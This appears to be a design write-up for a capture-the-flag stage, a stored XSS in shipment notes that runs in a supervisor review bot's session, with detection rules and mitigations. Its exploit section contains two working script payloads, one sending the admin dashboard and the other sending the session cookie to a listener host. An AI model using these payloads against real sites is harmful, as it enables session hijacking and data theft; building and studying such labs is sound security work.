# Stage 2: Stored XSS in shipment notes (web flag)

Agents attach handling notes to shipments, and a supervisor reviews new notes
shortly after they are filed. The note body is escaped in the agent's own view
but rendered unescaped in the supervisor review queue, so a note can run script
in the supervisor's session. That session reaches the operations dashboard, where
the web flag lives.

- **Goal:** read the web flag from the supervisor-only operations dashboard.
- **Hand-off:** the admin session reaches `/admin/upload`, the Stage 3 entry.
- **Control:** F2, every admin route checks the admin session server-side, so
  the agent role cannot reach the dashboard directly; F7, the note body is an
  XSS sink only, never the SSTI sink (that is the upload preview in Stage 3).
- **Detection:** rule 100111 (the stored payload, tagged `xss=1`) and rule
  100112 (the supervisor area reached by a non-browser client replaying the
  stolen cookie, tagged `replay=1`).

## What the attacker sees

As `agent01` (Stage 1), opening a shipment shows a "handling notes" box whose
help text says notes are reviewed by the operations supervisor. The supervisor's
session cookie is not `HttpOnly`, and a headless review bot opens the queue on a
60-second timer.

## Intended exploit

File a note that runs in the supervisor's browser. Two equivalent payloads; both
rely on the note rendering unescaped in the review queue.

Fetch the admin-only dashboard from inside the supervisor session and beacon it
to a listener on the operator workstation:

```html
<script>
fetch('/admin/dashboard').then(r => r.text())
  .then(t => { new Image().src = 'http://10.10.10.1:8099/x?d=' + encodeURIComponent(t); });
</script>
```

Or steal the session cookie directly, since it is readable by script, and replay
it:

```html
<script>new Image().src='http://10.10.10.1:8099/x?c='+encodeURIComponent(document.cookie)</script>
```

Start a listener on the operator workstation, file the note, and wait for the
review cycle. The dashboard (or the cookie) comes back; the **web flag** is shown
on the operations dashboard as the "portal build token".

## Why the other routes are dead ends

| Attempt | Result |
|---------|--------|
| `GET /admin/dashboard` as the agent | 403, admin routes are gated server-side (F2) |
| Read the flag over plain HTTP without the XSS | the flag is only rendered inside the admin session; no unauthenticated path reaches it |
| Put the payload where the agent view renders it | the agent view escapes the body; only the review queue renders it unescaped (F7) |

## Mitigation (for the write-up)

Escape the note body in the review queue (drop the `| safe`), set the session
cookie `HttpOnly`, and add a Content-Security-Policy that forbids inline script.
